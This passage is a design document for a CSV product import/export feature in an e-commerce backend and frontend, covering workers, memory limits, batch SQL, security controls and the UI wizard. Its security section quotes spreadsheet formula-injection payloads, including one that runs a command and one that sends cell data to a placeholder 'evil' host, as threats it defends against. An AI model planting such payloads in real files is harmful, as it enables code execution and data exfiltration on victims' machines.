
`download_url` is minted per request with a **1-hour** TTL (EXP-T01) and
`response-content-disposition=attachment; filename="…"`. It is `null` in any non-`completed`
state. `expires_at` is one hour from *this* response, not from job completion.

An export of zero rows is `completed` with `row_count: 0` and a header-only file — not an error.

---

## 7. The worker: streaming, batching, and the memory argument

### 7.1 asynq task contract

Following media §6.1 verbatim: `<feature>:<verb>` type names, exported consts, ID-only payloads
carrying `auth.TenantRef`, `auth.RunAsTenant` for tenant context, deterministic `TaskID`,
enqueue-after-commit, explicit `Timeout` and `Retention`, `asynq.SkipRetry` for permanent
failures, `RegisterTasks(mux, deps)` per feature.

```go
const (
    TaskTypeImportProcess = "import:process"    // importer/task.go
    TaskTypeExportGenerate = "export:generate"  // exporter/task.go
    TaskTypeCSVReap        = "csv:reap"         // importer/task.go, periodic
)

type ImportProcessTask struct {
    auth.TenantRef                    // organization_id, user_id, role
    JobID     uuid.UUID `json:"job_id"`
    RequestID string    `json:"request_id"`
}
type ExportGenerateTask struct {
    auth.TenantRef
    JobID     uuid.UUID `json:"job_id"`
    RequestID string    `json:"request_id"`
}
```

| Task | Queue | TaskID | MaxRetry | Timeout | Retention |
|---|---|---|---|---|---|
| `import:process` | `default` | `import:process:{job_id}` | 3 | **15 m** | 24 h |
| `export:generate` | `low` | `export:generate:{job_id}` | 3 | 10 m | 24 h |
| `csv:reap` | `low` | none (periodic, every 2 m) | 1 | 60 s | 1 h |

Timeout is 15 m against a 10 m budget (IMP-T05) so a slow-but-healthy job is not killed on the
boundary; the reaper's 5-minute heartbeat window is the real liveness signal.

`asynq.SkipRetry` for: job row not visible under RLS (deleted, or a forged `org_id`), job already
terminal, `TOO_MANY_ROWS`, source object gone, source not decodable as text. Retry for: S3 5xx,
Postgres connection loss, context deadline.

`csv:reap` carries no `TenantRef` and uses `db.WithTx` against a cross-tenant sweep of
`import_jobs`/`export_jobs` by `heartbeat_at` — the one place in this feature that runs
untenanted, mirroring media's purge sweeper. It only ever writes `status='failed'` and never
reads customer data beyond ids.

### 7.2 The read path

```
objstore.GetStream(key)                 io.ReadCloser, streamed from S3
  └─ bufio.Reader(64 KiB)               one fixed buffer for the whole job
      └─ BOM strip + delimiter sniff    first 4 KiB only, then rewound via bufio.Peek
          └─ csv.Reader                 LazyQuotes=false, FieldsPerRecord=len(header),
             ReuseRecord=true           TrimLeadingSpace=true
              └─ mapRow()               []string -> rowInput, using the mapping index built once
                  └─ validate()         product.* validators, no allocation beyond the row
                      └─ batch[…]       slice with cap 500, pre-allocated, reset with batch[:0]
```

`csv.Reader.ReuseRecord = true` is load-bearing: without it Go allocates a fresh `[]string` and
fresh backing strings per record, which is exactly the 50 000-allocations-retained pattern that
turns a streaming reader into a whole-file buffer.

**Caps enforced during the read** (the zip-bomb-equivalent defences):

| Cap | Value | On breach |
|---|---|---|
| Object size | 25 MiB | rejected at the S3 policy edge, re-checked by `Head` |
| Records | 50 000 | job never created (400 `TOO_MANY_ROWS`) |
| Single field | 64 KiB | row error `field_too_large`; the row is skipped, the job continues |
| Single record | 256 KiB | row error `record_too_large` |
| Columns | 200 | 422 `INVALID_MAPPING` at create |
| Individual errors | 100 000 | job short-circuits to `failed` / `too_many_errors` |

The single-field cap closes the one way a 25 MB file can still cause an unbounded allocation:
an unterminated quote makes `encoding/csv` accumulate the remainder of the file into one field.

### 7.3 The write path — batch upsert, 500 rows per transaction

Per batch, one `auth.RunAsTenant` call containing:

```sql
-- 1. upsert the products
WITH input AS (
  SELECT * FROM unnest($1::text[],  $2::citext[], $3::text[],   $4::numeric[],
                       $5::numeric[], $6::numeric[], $7::product_status[], $8::text[][],
                       $9::int[])
    AS t(name, sku, description, price, compare_at_price, cost, status, tags, row_number)
)
INSERT INTO products (organization_id, name, sku, description, price,
                      compare_at_price, cost, status, tags, created_by)
SELECT (SELECT app_current_org()), i.name, i.sku, i.description, i.price,
       i.compare_at_price, i.cost, i.status, i.tags, $10::uuid
FROM input i
ON CONFLICT (organization_id, sku) DO UPDATE
   SET name = EXCLUDED.name, description = EXCLUDED.description, price = EXCLUDED.price,
       compare_at_price = EXCLUDED.compare_at_price, cost = EXCLUDED.cost,
       status = EXCLUDED.status, tags = EXCLUDED.tags, updated_at = now()
RETURNING id, sku, (xmax = 0) AS inserted;
```

- `xmax = 0` distinguishes an insert from an update in the same statement — that is what feeds
  `created_rows` / `updated_rows`, and what the per-batch plan check consumes.
- When `update_existing_by_sku = false`, the conflict clause becomes `DO NOTHING` and the same
  `RETURNING` is used **negatively**: every SKU in the batch that does not come back is a
  duplicate, and gets an error row `duplicate_sku_existing` (IMP-T03). No pre-`SELECT` needed,
  and no TOCTOU window.
- **A SKU may appear at most once per batch.** Postgres raises
  *"ON CONFLICT DO UPDATE command cannot affect row a second time"* otherwise. The in-file
  seen-SKU map (§7.4) guarantees this by construction: the second occurrence never reaches a
  batch, it becomes `duplicate_sku_in_file`.
- Category links, when `category_path` is mapped, in the same transaction:
  `DELETE FROM product_categories WHERE product_id = ANY($1)` followed by an
  `INSERT … SELECT … ON CONFLICT DO NOTHING`. **The mapped cell replaces the product's category
  set**, which is what makes export→import lossless (EXP-T02).
- Then, still in the same transaction:
  `UPDATE import_jobs SET processed_rows=…, success_rows=…, created_rows=…, updated_rows=…,
   error_rows=…, error_count=…, resume_after_row=$n, heartbeat_at=now() WHERE id=$1 AND status='processing'`
  and `INSERT INTO import_job_errors …` for this batch's errors.

**Per-batch plan check (IMP-T07, second half).** Before the upsert, inside the same transaction:
`plan.CheckLimitN(ctx, tx, plan.ResourceProducts, insertsInThisBatch)`. On 402 the batch rolls
back, every row in it is written as `plan_limit_reached` error rows in a *separate* transaction,
and the job **stops** at `completed_with_errors` with `error_message` naming the quota. It does
not thrash through 90 more batches that will all fail. This is what catches the case where
another user created products while the import was running.

**Activity.** One `activity.Record(EntityImport, jobID, ActionImported, {created, updated, failed})`
per job, written in the final transaction. **Not one per product** — a 50 000-row import would
otherwise write 50 000 `activity_logs` rows, and ten such imports would put half a million rows
in a table whose only reader is a 20-item dashboard feed. Flagged in §14.

### 7.4 The memory argument (IMP-T05: 50k rows in < 10 min, worker RSS < 512 MB)

Everything the job holds at steady state:

| Allocation | Size | Why bounded |
|---|---|---|
| `bufio.Reader` | 64 KiB | fixed, one per job |
| `csv.Reader` record | ≤ 256 KiB | `ReuseRecord=true` — one record buffer, reused |
| batch slice | 500 rows × ~1.5 KiB | pre-allocated cap, reset with `batch[:0]`, never grown |
| pgx array params | ~1 MiB | 9 arrays of 500 elements, rebuilt per batch |
| **seen-SKU map** | 50 000 × ~48 B ≈ **2.4 MiB** | bounded by the 50 000-row cap. Required for in-file duplicate detection (IMP-T03) and for the ON CONFLICT single-touch rule |
| category path cache | ≤ ~5 000 × ~80 B ≈ 400 KiB | bounded by distinct paths, itself bounded by the org's category count |
| error buffer | ≤ 500 rows × 10 errors × ~200 B ≈ 1 MiB | flushed to `import_job_errors` every batch |
| error-report writer | 5 MiB | one S3 multipart part buffer, `Concurrency: 1` |
| **Total per job** | **≈ 10 MiB steady, < 32 MiB peak** | |

Worker concurrency for the `default` queue is capped at **4** (already set by media for
thumbnails); four concurrent imports ≈ 128 MiB peak, plus media's ~400 MiB worst case for image
decodes. Because both live on the same worker, the import queue is given its own weight and the
combined `runtime/debug.SetMemoryLimit` soft ceiling stays at 448 MiB against the 512 MiB target.

**The design that fails this test**, for contrast: `io.ReadAll` the object (25 MiB), then
`csv.ReadAll` (50 000 × 12 fields of fresh strings ≈ 90–140 MiB retained), then build 50 000
input structs (~75 MiB), then accumulate every error row in memory before writing the report.
That is 250–350 MiB *per job*, over the ceiling at concurrency 2. The three rules that avoid it —
never `ReadAll`, `ReuseRecord=true`, and stream the error report — are the whole argument.

**Time budget.** One sequential S3 read of ≤ 25 MB (~1 s) + 100 batch transactions at 30–60 ms
(~6 s of DB time) + category resolution served from the cache after first touch + the error-report
materialisation (one indexed scan of `import_job_errors`, streamed). Measured target well under
60 s; the 10-minute requirement has an order of magnitude of headroom, which is what absorbs a
slow database day.

### 7.5 Category resolution

Paths arrive as `"Apparel > Men > T-Shirts"`. Segments are split on `>`, trimmed, empty segments
dropped. Multiple paths in one cell are separated by `|`.

**The gotcha that shapes this design: `categories` has `UNIQUE (organization_id, name)` — names
are unique across the *whole org*, not per parent.** So `"Apparel > Men"` and `"Shoes > Men"`
cannot both exist. Resolution therefore works by **name, case-insensitively, org-wide**, and uses
the path only to verify:

1. Resolve the **leaf** segment by name. Found?
   - Walk its ancestor chain. If it equals the given path → resolved.
   - If it does not → row error `category_path_mismatch`, with both paths in the message.
2. Not found, `create_missing_categories = false` → row error `category_not_found` (IMP-T04).
3. Not found, `create_missing_categories = true`:
   - Path longer than 3 segments → `category_depth_exceeded` (the `depth BETWEEN 0 AND 2` CHECK
     is the backstop; we never let the insert fail).
   - Any intermediate segment that exists under a different parent → `category_name_conflict`.
   - `plan.CheckLimit(ctx, tx, plan.ResourceCategories)` per created node. Over quota → row error
     `category_plan_limit`; the row fails, **the job continues**. A category quota is not a reason
     to abandon 40 000 good product rows.
   - Create the missing ancestors top-down in the batch transaction, `slug` generated by the same
     rule categories uses, `sort_order = max(sibling)+1`, `status='active'`.

Resolved paths are memoised in a per-job `map[string]uuid.UUID` keyed by the lowercased full path.
A path is resolved at most once per job.

---

## 8. Error report and error vocabulary

### 8.1 Format

`orgs/{org_id}/imports/{job_id}/errors.csv`, UTF-8 with BOM, CRLF line endings (Excel), header:

```csv
row_number,column,field,value,issue,message,sku
17,Price,price,"-2",invalid_number,"Price must be a number with at most 2 decimals.",TSHIRT-BLU-L
23,Category,category_path,"Apparel > Men > Tops > Tees",category_depth_exceeded,"Category paths may be at most 3 levels deep.",MUG-01
41,SKU,sku,"TSHIRT-BLU-M",duplicate_sku_in_file,"This SKU already appeared on row 12.",TSHIRT-BLU-M
```

`row_number` is the **1-based source line as a spreadsheet shows it**: the header is line 1, so the
first data row is 2. Stated explicitly here because an off-by-one in this column is the single
most common support complaint in every CSV importer ever shipped.

`value` is truncated to 200 characters. Every field goes through the same formula-injection
escape as the export writer (§10.3).

### 8.2 Materialisation

Written by the worker at completion, streamed: one keyset-paged read of `import_job_errors`
(`ORDER BY row_number, id`, 1 000 rows per fetch) → `csv.Writer` → `io.Pipe` →
`objstore.NewMultipartWriter`. Nothing is buffered whole. `error_report_key` is set in the same
terminal-state transaction, so a job is never `completed_with_errors` with a dangling key.

If the report upload fails after retries, the job still reaches `completed_with_errors` with
`error_report_key = NULL`; the UI falls back to `error_preview` and hides the download button.
The data is not lost — it is in `import_job_errors` and a retry of the task re-materialises it.

### 8.3 Rows vs errors

`error_rows` counts **source rows** with at least one problem (this is the number the UI shows:
"4,950 imported, 50 failed"). `error_count` counts individual `(row, field)` errors. A row is
capped at **10** errors; beyond that the row carries a final `too_many_field_errors` entry.

### 8.4 `issue` vocabulary

Row-level (appear in the report and in `error_preview`):

`required` · `too_long` · `too_large` · `unsupported_value` · `invalid_number` ·
`negative_value` · `sku_pattern` · `duplicate_sku_in_file` · `duplicate_sku_existing` ·
`category_not_found` · `category_depth_exceeded` · `category_name_conflict` ·
`category_path_mismatch` · `category_plan_limit` · `plan_limit_reached` ·
`field_too_large` · `record_too_large` · `wrong_field_count` · `too_many_field_errors` ·
`internal`

Job-level `error_code` (only when `status = 'failed'`):

`worker_lost` · `source_unreadable` · `too_many_errors` · `storage_unavailable` · `internal`

---

## 9. Redis keys

Namespaced per the foundation's rule `<kind>:<feature>:<org_id>:<rest>`, `kind ∈ {rl, cache, lock, job}`.

| Key | Type | TTL | Purpose |
|---|---|---|---|
| `job:csv:{org_id}:active` | **sorted set**, member = `imp:{id}`/`exp:{id}`, score = lease deadline (unix) | 6 h idle | the 5-concurrent-jobs guard |
| `job:csv:{org_id}:upload:{token}` | string (JSON `{user_id, size_bytes, content_type, issued_at}`) | 30 min | single-use upload intent, consumed with `GETDEL` |
| `lock:csv:{org_id}:{job_id}` | string (worker id) | 5 min, renewed | worker lease; a second delivery of the same task finds it held and returns `SkipRetry` |
| `rl:csv:{org_id}:{window}` | counter | 60 s | 10 presigns + 10 creates + 10 previews per min per org |

**The concurrency guard, precisely (IMP-T09).** A bare `INCR`/`DECR` counter leaks a slot on every
worker crash and eventually bricks the org. A sorted set self-heals:

```
ZREMRANGEBYSCORE job:csv:{org}:active  -inf  <now>      -- evict expired leases
ZCARD            job:csv:{org}:active                    -- >= 5 ?  -> 429 JOB_LIMIT_REACHED
ZADD             job:csv:{org}:active  <now+30m>  <member>
```

executed as one Lua script so the check and the add are atomic. The worker renews the score on
each heartbeat and `ZREM`s on any terminal state. **Redis is not the authority**: the same
transaction that inserts the job row also runs

```sql
SELECT (SELECT count(*) FROM import_jobs WHERE status IN ('queued','processing'))
     + (SELECT count(*) FROM export_jobs WHERE status IN ('queued','processing')) AS active
```

(RLS-scoped, served by the two partial indexes) and rejects at ≥ 5. So a Redis flush degrades to
"slightly slower check", never to "unlimited jobs". Imports and exports **share** the budget, per
docs/03 §10 ("Import/export job creation — 5 concurrent jobs/org").

429 body: `{"error":{"code":"JOB_LIMIT_REACHED","message":"You already have 5 jobs running.",
"details":{"active":5,"limit":5}}}` with `Retry-After: 30`. `useApiMutation` turns that header
into a ticking cooldown on the button for free.

**Progress is deliberately *not* in Redis.** `processed_rows` is already written to the job row
inside every batch transaction, which costs nothing extra and is atomic with the data it
describes. A Redis progress cache would add a staleness class (poll shows 64%, refresh shows 58%)
in exchange for turning one indexed primary-key read per 2 s per watching user into zero. At 500
rows per batch the DB value moves in 1% steps, which is finer than the progress bar can render.
The rejected alternative is recorded here so nobody re-adds it.

---

## 10. Security design

Trust boundaries: (1) a presigned POST is a client-controlled write into our bucket;
(2) `POST /imports` accepts a client-supplied `storage_key`; (3) the CSV is attacker-controlled
input parsed server-side; (4) the exported CSV is a file we generate that will be opened in a
spreadsheet on someone's laptop; (5) signed download URLs are bearer capabilities.

There is **no SSRF surface**: nothing in this feature fetches a user-supplied URL. Stated
explicitly so nobody adds an "import from URL" convenience without a design review.

### 10.1 The upload

Identical controls to media §7.1, retuned:

| Policy condition | Value | Attack closed |
|---|---|---|
| `key` | exact, server-generated, **`eq` not `starts-with`** | client cannot choose the key, traverse out of its prefix, or overwrite another org's file |
| `content-length-range` | `[1, 26214400]` | a 5 GB body is rejected at the S3 edge and never costs us storage or bandwidth (IMP-T06) |
| `Content-Type` | `eq` the declared value | the stored object cannot be served as `text/html` |
| `x-amz-server-side-encryption` | `AES256` | encryption cannot be omitted |
| `acl` | `private` | cannot self-grant public-read |
| expiration | 10 minutes | a leaked policy is near-useless |

Rate limit 10 presigns/min/org on top of the global 100/min/user — a presign is cheap for us and
expensive for the bucket.

### 10.2 Path traversal and key confusion

`POST /imports` and `POST /imports/preview` accept a `file_key`. Four independent checks, in this
order, any of which alone is sufficient:

1. **Regex:** `^orgs/[0-9a-f-]{36}/imports/[A-Za-z0-9_-]{22}\.csv$`. No `..`, no `//`, no control
   characters, no percent-encoding, no unicode — the token alphabet is base64url and nothing else.
   Rejecting by allowlist rather than by scanning for `..` is what makes the encoding tricks
   (`%2e%2e`, `..%2f`, overlong UTF-8, `..\`) irrelevant.
2. **Prefix equality:** the org segment must equal the *request's* org id, byte for byte.
3. **Redis upload intent:** `GETDEL job:csv:{org}:upload:{token}`; absent ⇒ 400
   `UPLOAD_NOT_FOUND` (covers expired, replayed, and never-issued, indistinguishably — media's
   precedent). The intent record also carries the org, checked again.
4. **`Head` under the API's IAM policy**, which is itself scoped to `orgs/*/imports/*`.

Checks 1, 2 and 4 hold with Redis down; Redis is availability-critical, not integrity-critical.

### 10.3 CSV / formula injection — export **and** the error report

A cell beginning with `=`, `+`, `-`, `@`, tab or CR is interpreted as a formula by Excel, Sheets
and LibreOffice. `=cmd|'/c calc'!A1` and `=HYPERLINK("https://evil/?d="&A2,"Click")` execute or
exfiltrate on open. The data is ours only in the sense that a tenant's user typed it; a product
name is fully attacker-controlled and the file is opened *outside* the browser sandbox, so no
CSP, no `nosniff`, no output encoding helps.

**The escape, and the rule that makes it reversible:**

- **On write** (export writer *and* error-report writer): a field whose first character is one of
  `= + - @ \t \r` is emitted with a single leading `'` prepended, and the whole field is quoted.
  A field already beginning with `'` followed by one of those characters gets a second `'`.
- **On read** (the import scanner, applied to every cell before validation): if a field begins
  with `'` and the character after it is one of `= + - @ \t \r ' `, drop exactly **one** leading
  `'`.

The two rules are exact inverses, so a product named `-Sale item` round-trips byte-identically
(EXP-T02) *and* never lands in a cell that a spreadsheet will evaluate. Naively prefixing `'`
without the paired strip would corrupt data on every round trip, which is how most
implementations get this wrong. Also enforced: `\r`, `\n` and `\0` are never emitted raw — the
writer quotes fields containing them, and NUL is stripped.

Belt and braces on delivery: the signed download URL sets
`response-content-type=text/csv; charset=utf-8` and
`response-content-disposition=attachment; filename="…"`, so a browser downloads rather than
renders, and the filename is a server-sanitized `[A-Za-z0-9._-]{1,80}`.

### 10.4 Oversize / bomb handling

No decompression is ever performed. A gzip or zip payload is not "unpacked with a limit" — it is
**refused**, by sniffing the first 512 B for `1F 8B` (gzip), `PK\x03\x04` (zip), `%PDF`, `\x7FELF`,
`MZ`, and UTF-16/32 BOMs, → 400 `UNSUPPORTED_MEDIA_TYPE`. The remaining amplification vectors are
all bounded by the caps in §7.2: 25 MiB object, 50 000 records, 64 KiB field, 256 KiB record,
200 columns, 100 000 errors. Each has a named limit and a named failure mode.

### 10.5 Tenant isolation

- Every store query runs under RLS via `db.WithTenantTx` / `auth.RunAsTenant`. There is no query
  in `importer/` or `exporter/` whose only tenant guard is an application-level `WHERE`.
- A cross-tenant job id is **404**, byte-identical to a non-existent one, on `GET /imports/{id}`,
  the error report, retry, and `GET /exports/{id}`.
- The worker re-establishes tenant context from the payload and runs under the same RLS, so a
  **forged `org_id` in a task payload finds zero rows** and the handler `SkipRetry`s. It cannot
  reach another tenant's job, products or categories.
- `import_job_errors` carries `organization_id` with its own policy *and* the composite FK, so an
  Org A error row cannot be attached to an Org B job.
- **Download URLs are the one bearer capability in the feature.** They are minted only after the
  RLS-scoped row lookup succeeds, are signed for 15 min (error report) or 1 h (export), and point
  at keys containing a 128-bit random segment under an org-scoped prefix that is excluded from the
  CDN. A leaked URL exposes exactly one file for at most an hour; it cannot be modified into
  another org's key, because the signature covers the key.

### 10.6 Authorization

- `/imports*` mounts `RequireRole(RoleAdmin, RoleManager)`; `/exports*` mounts
  `RequireRole(RoleAdmin, RoleManager, RoleViewer)`. Flat allowlists, no hierarchy, greppable.
- `ReadOnlyGuard` on every import mutation; **not** on `POST /exports` (§6, justified).
- The worker derives nothing from a request: role is carried for `activity` attribution only and
  is never used as an authorization input. A task cannot escalate.
- Abuse case tested explicitly: *viewer POSTs `/imports` → 403; viewer POSTs `/exports` → 202;
  viewer GETs `/imports/{id}` of their own org → 403.*

### 10.7 Residual risks accepted

| Risk | Position |
|---|---|
| An export URL shared outside the org stays valid for up to 1 h | inherent to signed URLs; TTL is the exposure window, keys are unguessable |
| A CSV uploaded but never imported sits in the bucket for 7 days | needed for retry; lifecycle rule + presign rate limit bound it |
| Export is not a point-in-time snapshot (§11.2) | documented; a product edited mid-export may appear with either version |
| An import over the products quota partially applies (first N batches land) | deliberate: partial success with an exact report beats an all-or-nothing 50 000-row transaction, which would hold locks for minutes |

---

## 11. Export worker

### 11.1 Column set — the round-trip contract (EXP-T02)

```csv
sku,name,description,price,compare_at_price,cost,status,tags,category_paths,image_urls,created_at,updated_at
```

- `tags` — comma-separated inside one quoted field.
- `category_paths` — full paths, `|`-separated: `Apparel > Men > T-Shirts|Sale`.
- `image_urls` — `|`-separated, **read-only**. The importer ignores this column (a URL is not an
  upload; attaching images by URL is a different feature with its own SSRF threat model).
- `created_at` / `updated_at` — read-only, ignored on import.
- UTF-8 **with BOM**, CRLF. Excel misreads UTF-8 without a BOM; the importer strips a leading BOM,
  so the round trip is clean.

**Round-trip guarantee, stated precisely:** exporting an org and re-importing the same file into
the same org with `update_existing_by_sku: true` and the identity column mapping leaves every
product byte-identical in every field the importer owns (`name`, `sku`, `description` after the
idempotent sanitizer, all three prices, `status`, `tags`, category links). Images, `created_at`,
`created_by` and activity history are untouched because the upsert does not write them. Importing
into a *different* org reproduces everything except images, which is a stated limitation.

### 11.2 Streaming

`product.StreamExport` is called once per page (1 000 rows) inside its **own**
`auth.RunAsTenant` call, using the keyset cursor the products contract already guarantees
(`id` appended as a tiebreaker in the same direction on every sort). Rows are encoded straight
into a `csv.Writer` over an `io.Pipe` feeding `objstore.NewMultipartWriter`.

**Why not one long transaction:** holding a snapshot across an S3 multipart upload means blocking
on network I/O with an open transaction, against an `idle_in_transaction_session_timeout` of 30 s
and a `statement_timeout` of 15 s. Paging without a snapshot means a product edited mid-export may
appear twice or not at all. That anomaly is accepted and documented; a stable snapshot is not
worth a class of production incidents where a slow S3 wedges a database connection.

Memory: 1 000 rows × ~1 KiB + one 5 MiB multipart part ≈ 6 MiB per export job.

`row_count`, `file_bytes` and `finished_at` are written in the terminal transaction. Then
`activity.Record(EntityExport, jobID, ActionExported, {row_count, filters})`.

---

## 12. Go package layout

```
e-commerce-api/
├── cmd/
│   ├── api/main.go              ← + importer.Routes(...), exporter.Routes(...)   (2 lines)
│   └── worker/main.go           ← + importer.RegisterTasks(mux, deps),
│                                    exporter.RegisterTasks(mux, deps)            (2 lines)
├── internal/objstore/
│   ├── store.go                 ← PresignPost, Head, GetRange, GetStream, MultipartWriter,
│   │                               SignedGetURL, Delete  (concrete, AWS SDK v2)
│   └── store_test.go            ← MinIO via testcontainers
├── importer/
│   ├── handler.go               ← Presign, Preview, Create, List, Get, ErrorReport, Retry
│   ├── store.go                 ← job CRUD, batch upsert, error rows, plan + concurrency checks
│   ├── scanner.go               ← BOM strip, delimiter sniff, content sniff, RFC-4180 record
│   │                               reader, caps, record counting, resume fast-forward
│   ├── mapping.go               ← target-field registry, mapping validation, auto-suggest table
│   ├── rowvalidate.go           ← cell -> product input, via the product/ seam
│   ├── category.go              ← path resolution, create-missing, per-job cache
│   ├── report.go                ← error-report materialisation (streamed)
│   ├── keys.go                  ← key generation + strict prefix/regex validation
│   ├── intent.go                ← Redis upload intent (issue / GETDEL consume)
│   ├── concurrency.go           ← the ZSET Lua guard + the SQL fallback
│   ├── task.go                  ← import:process, csv:reap, RegisterTasks
│   ├── types.go
│   ├── scanner_test.go          ← IMP-T02/T05/T06 fixtures: BOM, CRLF, quoted newlines,
│   │                               unterminated quote, gzip, 50k rows, 25 MB
│   ├── store_test.go            ← IMP-T03/T04/T07 (testcontainers Postgres)
│   └── task_test.go             ← IMP-T08 resume-after-crash
├── exporter/
│   ├── handler.go               ← Create, List, Get
│   ├── store.go                 ← job CRUD, concurrency check (shares importer's? no — see below)
│   ├── writer.go                ← column set, formula-injection escaping, BOM, CRLF
│   ├── keys.go
│   ├── task.go                  ← export:generate, RegisterTasks
│   ├── types.go
│   └── writer_test.go           ← EXP-T02 round trip, injection escaping
├── product/seam.go              ← the four validators + ParseListFilters + StreamExport (§4)
└── migrations/0005_import_export_jobs.sql
```

The concurrency guard is needed by both features. It lives in `importer/concurrency.go` and
`exporter` imports it — a second, explicitly-named cross-feature edge, in the same direction as
the product seam (`exporter → importer` for one function, never the reverse). The alternative,
promoting it to `web/`, would put a job-scheduling rule into the HTTP foundation. Flagged in §14.

---

## 13. Frontend

### 13.1 File layout (`e-commerce-web/`)

```
app/(app)/imports/
  page.tsx                       ← job list + "New import" (opens the wizard route)
  new/page.tsx                   ← the wizard
  [id]/page.tsx                  ← progress / result for one job
  loading.tsx                    ← <TableSkeleton rows={25} columns={6} />
components/imports/
  import-wizard.tsx              ← the state machine owner; renders one step
  steps/step-upload.tsx
  steps/step-mapping.tsx
  steps/step-validate.tsx
  steps/step-confirm.tsx
  steps/step-progress.tsx
  steps/step-result.tsx
  wizard-stepper.tsx             ← <ol> with aria-current="step"
  column-mapping-row.tsx         ← one header -> one Radix Select
  preview-table.tsx              ← the 100-row dry run
  active-imports-banner.tsx      ← persists on /products and /imports
  import-status-badge.tsx        ← wraps <StatusBadge>
components/exports/
  export-csv-button.tsx          ← in the product-list toolbar
  export-ready-toast.tsx         ← download-link notification
hooks/imports/
  use-import-wizard.ts           ← the reducer (§13.3)
  use-import-job.ts              ← polling query with backoff + stop
  use-csv-upload.ts              ← presign -> XHR -> (no register step)
  use-active-imports.ts          ← drives the banner
hooks/exports/use-export-job.ts
lib/imports/
  csv-preview.ts                 ← client-side RFC-4180 header/row preview + row count
  suggest-mapping.ts             ← header -> field heuristics
  constants.ts                   ← MAX_CSV_BYTES, MAX_CSV_ROWS, TARGET_FIELDS
types/imports.ts                 ← §13.6
```

Everything inherited is inherited: `apiPost`/`useApiQuery`/`useApiMutation`, the shared 402
upgrade modal, `notify`, `useConfirm`, `<Field>`, `<Table>`, `<PageHeader>`, `TableSkeleton`,
`EmptyState`, `ErrorState`, `StatusBadge`. `/imports` is already registered in `NAV_ITEMS`
(frontend contract §12.2) with `roles: ["admin","manager"]` — this feature only fills it in.

### 13.2 Component tree

```
<ImportsPage>                                     app/(app)/imports/page.tsx
├── <PageHeader title="Imports" actions={<Button>New import</Button>}/>
├── <ActiveImportsBanner/>                        polls while any job is queued|processing
└── <Table caption="Import jobs">                 file, status badge, rows, who, when, actions

<ImportWizard>                                    app/(app)/imports/new/page.tsx
├── <WizardStepper steps={6} current=…/>          <ol>, aria-current="step"
├── step === 'upload'    → <StepUpload>
│     ├── <Dropzone>       real <input type="file" accept=".csv,text/csv"> + drop target
│     └── <PreviewSummary> filename, size, detected delimiter, header list, row count
├── step === 'mapping'   → <StepMapping>
│     ├── <ColumnMappingRow> × header
│     │     └── <Select aria-label={`Map column ${header}`}>   ← REQUIRED, see §13.5
│     ├── <Checkbox id="update_existing_by_sku">
│     ├── <Checkbox id="create_missing_categories">
│     └── <FormAlert tone="error">                unmapped name/sku, duplicate targets
├── step === 'validate'  → <StepValidate>
│     ├── <PreviewTable>   100 rows, per-row status, offending cells marked
│     └── <ErrorSummary>   counts by issue, anchor links back to the mapping step
├── step === 'confirm'   → <StepConfirm>
│     ├── summary: "5,000 rows · ~4,950 will import · quota after: 5,342 / 10,000"
│     └── quota bar; blocked + upgrade link when would_exceed
├── step === 'progress'  → <StepProgress>          <Progress role="progressbar">, 2 s poll
└── step === 'result'    → <StepResult>            completed | completed_with_errors + download
                                                    | failed + <Button>Retry</Button>
```

### 13.3 Wizard state machine

One reducer in `use-import-wizard.ts`. No new dependency; the graph is small and explicit.

```
                 FILE_ACCEPTED            HEADERS_PARSED
   idle ──────────────► parsing ──────────────► mapping ◄───────────┐
     ▲                     │ PARSE_FAILED                           │ BACK
     │ RESET               ▼                                        │
     └──────────────── upload_error                          validate_failed
                                                                    ▲
   mapping ──VALIDATE──► validating ──PREVIEW_OK──► validated ───────┘
                              │ PREVIEW_ERR            │ CONTINUE
                              ▼                        ▼
                        validate_failed            confirming
                                                       │ START (blocked while would_exceed)
                                                       ▼
                                                   submitting
                                          202 │            │ 402 / 429 / 400
                                              ▼            ▼
                                          tracking     confirming (error surfaced in place)
                                              │ terminal status
                                              ▼
                                            result ──RETRY──► submitting
```

Rules the reducer enforces:

- The **file is uploaded to S3 during `parsing`**, not on Start. By the time the user reaches
  Confirm the bytes are already in the bucket, so Start is a single fast `POST /imports` and the
  Confirm→Progress transition is instant. Changing the file resets to `idle` and abandons the key
  (the lifecycle rule cleans it up).
- `mapping → validating` is blocked client-side unless `name` and `sku` are both mapped and no
  target is mapped twice. The server re-checks (422 `INVALID_MAPPING`); the client check exists so
  the user is not sent on a round trip to learn it.
- `confirming` disables Start when `plan.would_exceed` is true and renders the upgrade link. If
  the server disagrees (someone else created products meanwhile) the 402 arrives and the **shared
  upgrade modal** opens automatically — the wizard builds nothing of its own and simply stays on
  `confirming`.
- **Leaving the wizard is a supported action, not an error.** Once `tracking` is entered the job
  id is authoritative and lives server-side; navigating away is fine, the banner takes over.
  A `beforeunload` guard is attached **only** in `parsing` (an in-flight upload) — never later.

### 13.4 Polling and the persistent banner

- `use-import-job(id)`: `useApiQuery(["imports", id], …)` with `refetchInterval` = **2 s** while
  non-terminal, backing off to 5 s after 2 minutes, and `false` in any terminal state. It never
  polls forever.
- `<ActiveImportsBanner>`: `useApiQuery(["imports", {status:"queued,processing"}], …)`,
  `refetchInterval` 5 s while non-empty, `false` when empty. Rendered on `/products` and
  `/imports`. It is server-driven, not `localStorage`-driven, so it survives a different browser
  and shows a colleague's import too. Text: *"Importing products-aug.csv — 64%"* with a link to
  `/imports/{id}`; on completion it swaps to a success line with the same link for 30 s.
- On terminal transition the hook fires `notify.success` / `notify.warning` / `notify.error` and
  invalidates `["products"]` so the list reflects the new rows.
- **Export:** `<ExportCsvButton>` reads the product list's *current* filter state, `POST /exports`,
  `notify.info("Preparing your export", "We'll notify you when it's ready.")`, then polls
  `["exports", id]` every 2 s. On `completed`, `notify.success` with a **Download** action opening
  `download_url`. If the toast is missed, `/imports` also lists recent exports with a Download
  button that re-mints the URL. Viewers see this button; they do not see "Import CSV".

### 13.5 Accessibility (WCAG 2.1 AA — a build gate)

- **Every Radix `Select` gets an explicit `aria-label`.** `SelectTrigger` renders a
  `<button role="combobox">`; RTL resolves an adjacent label but axe does not. The column-mapping
  screen is the densest concentration of Selects in the product, so this is where the rule pays:
  `aria-label={`Map column ${header}`}` on every trigger, plus a visible column name beside it.
- Stepper is an `<ol>` of `<li>`; the active step carries `aria-current="step"`; completed steps
  say "completed" in `sr-only` text, not by colour.
- Progress is `role="progressbar"` with `aria-valuenow/min/max` **and** a visible percentage and a
  row count. An `aria-live="polite"` region announces at 25/50/75/100% only — not every tick.
